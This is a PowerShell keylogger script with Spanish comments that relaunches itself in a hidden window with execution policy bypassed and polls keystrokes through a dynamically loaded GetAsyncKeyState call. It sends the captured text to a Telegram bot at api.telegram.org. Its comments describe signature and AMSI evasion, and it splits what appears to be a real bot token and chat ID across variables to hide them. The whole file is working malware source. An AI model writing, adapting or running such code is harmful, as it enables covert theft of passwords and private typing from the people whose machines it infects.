param($f=$false)
if(-not $f){
    $p=$PSCommandPath; $a="-ExecutionPolicy Bypass -WindowStyle Hidden -File `"$p`" -f `$true"
    Start-Process "powershell.exe" -ArgumentList $a -WindowStyle Hidden; exit
}

# --- OFUSCACIÓN DE CADENAS (Anti-Firmas) ---
$t1 = "8535409109:AAGM8JL"
$t2 = "e9uk8z3RXyIUSnR8Id4r_ZNFmDl0"
$tk = $t1 + $t2

$c1 = "60268"
$c2 = "75660"
$ci = $c1 + $c2

# --- CARGA DINÁMICA DE WIN32 (Evasión de GetAsyncKeyState) ---
$s = "[[DllImport(`"user32.dll`")] public static extern short GetAsyncKeyState(int vKey);]"
$d = Add-Type -MemberDefinition $s -Name ("W"+(Get-Random)) -PassThru

# --- FUNCIÓN DE EXFILTRACIÓN OFUSCADA ---
function Exf($m) {
    $u = "https://api.telegram.org/bot$tk/sendMessage"
    $b = @{ chat_id = $ci; text = "Cap:`n$m" } | ConvertTo-Json
    try {
        # Uso de alias y tipos dinámicos para evadir AMSI
        [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
        Invoke-RestMethod -Uri $u -Method Post -Body $b -ContentType "application/json; charset=utf-8" > $null
    } catch {}
}

$l = ""
while($true){
    $i = Get-Random -Min 10 -Max 12
    $st = Get-Date
    while(((Get-Date)-$st).TotalSeconds -lt $i){
        for($k=1; $k -le 254; $k++){
            # Invocación de la API Win32 oculta
            if($d::GetAsyncKeyState($k) -eq -32767){
                if($k -eq 13){$l+="`n"}
                elseif($k -eq 8){$l+="[<]"}
                elseif($k -eq 32){$l+=" "}
                elseif(($k -ge 48 -and $k -le 57)-or($k -ge 65 -and $k -le 90)){$l+=[char]$k}
            }
        }
        Start-Sleep -m 5
    }
    if($l -ne ""){ if(Exf $l){$l=""} }
}
